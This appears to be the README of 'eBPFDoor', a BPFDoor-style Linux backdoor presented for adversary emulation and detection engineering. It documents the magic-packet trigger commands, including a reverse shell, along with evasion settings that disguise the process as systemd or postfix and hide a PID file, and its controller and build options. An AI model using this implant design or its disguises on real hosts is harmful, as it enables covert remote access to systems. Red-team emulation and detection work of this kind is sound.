# eBPFDoor
Enhanced BPFDoor for Adversary Emulation and Detection Engineering

## Disclaimer
> [!WARNING]
> This project and all associated materials are provided **strictly for authorized red teaming and educational purposes only**.
> 
> **Unauthorized engagements using this project and associated materials are strictly prohibited**. Unauthorized access on devices using this project and associated materials may cause serious legal consequences.

## Getting Started

### Magic Packet
```cpp
enum COMMAND : uint32_t {
    SHELL   = 0x010,    // Reverse Shell
    CLOSE   = 0x020,    // Exit
    SLEEP   = 0x030,    // Sleep
    ALIVE   = 0x040,    // Ping
    SYNCR   = 0x060,    // Sync Seed for srand
};

#pragma pack(push, 1)
struct magic_packet {
    COMMAND         cmd;
    int             param_1;
    unsigned int    param_2;
    unsigned short  param_3;
    unsigned long   param_4;
    uint32_t        param_5;
    char            param_6[MAX_CMD_LEN];
    char            password[14];
} __attribute__((packed));
#pragma pack(pop)
```

### Configuration
```c
#define PID_PATH "/tmp/.bpf.pid"
#define FILE_AM_TIME 1225394236
#define PROCESS_NAME "/usr/lib/systemd/systemd"
#define FORK_PROCESS_NAME "/usr/libexec/postfix/master"
#define PASSWORD "justforfun"
#define MAX_CMD_LEN 1024
```

### Control
```bash
usage: controller.py [-h] [--proto {udp,tcp,icmp,udp6,tcp6,icmp6}] [--dst DST] [--sport SPORT] [--dport DPORT] [--iface IFACE] [--duration DURATION] [--seed SEED]
                     [--server-ip SERVER_IP] [--server-port SERVER_PORT] [--enum-size {1,2,4}] [--dry-run] [--password PASSWORD] [--command COMMAND]
                     [--max-cmd-len MAX_CMD_LEN] [--ulong-size {4,8}]
                     {shell,close,sleep,alive,syncr}

positional arguments:
  {shell,close,sleep,alive,syncr}
                        command to invoke

options:
  -h, --help            show this help message and exit
  --proto {udp,tcp,icmp,udp6,tcp6,icmp6}
  --dst DST
  --sport SPORT
  --dport DPORT
  --iface IFACE
  --enum-size {1,2,4}   sizeof(COMMAND); default 4 (GCC default). Set to 1/2 if built with -fshort-enums (default: 4)
  --dry-run             print only, do not send (default: False)
  --password PASSWORD   Beacon password (default: justforfun)

per-command options:
  --duration DURATION   sleep: seconds (default: 60)
  --seed SEED           syncr: srand seed (supports 0x..) (default: 0)
  --server-ip SERVER_IP
                        alive: beacon target IP (default: 127.0.0.1)
  --server-port SERVER_PORT
                        alive: beacon target UDP port (default: 4444)
  --command COMMAND     shell: command line (goes to param_6, length into param_4) (default: )
  --max-cmd-len MAX_CMD_LEN
                        sizeof(param_6) in C++ (MAX_CMD_LEN) (default: 1024)
  --ulong-size {4,8}    sizeof(unsigned long): 8=LP64 Linux, 4=ILP32/LLP64 (default: 8)
```

### 

## Build
```bash
# Compile Commands
make            # Default
make clean      # Cleanup
make strip      # Symbol Removal
make rebuild    # Build After Cleanup
```


## References
* [https://github.com/gwillgues/BPFDoor](https://github.com/gwillgues/BPFDoor)
* [https://github.com/libbpf/bpftool](https://github.com/libbpf/bpftool)
* [https://www.infradead.org/~mchehab/kernel_docs/networking/filter.html](https://www.infradead.org/~mchehab/kernel_docs/networking/filter.html)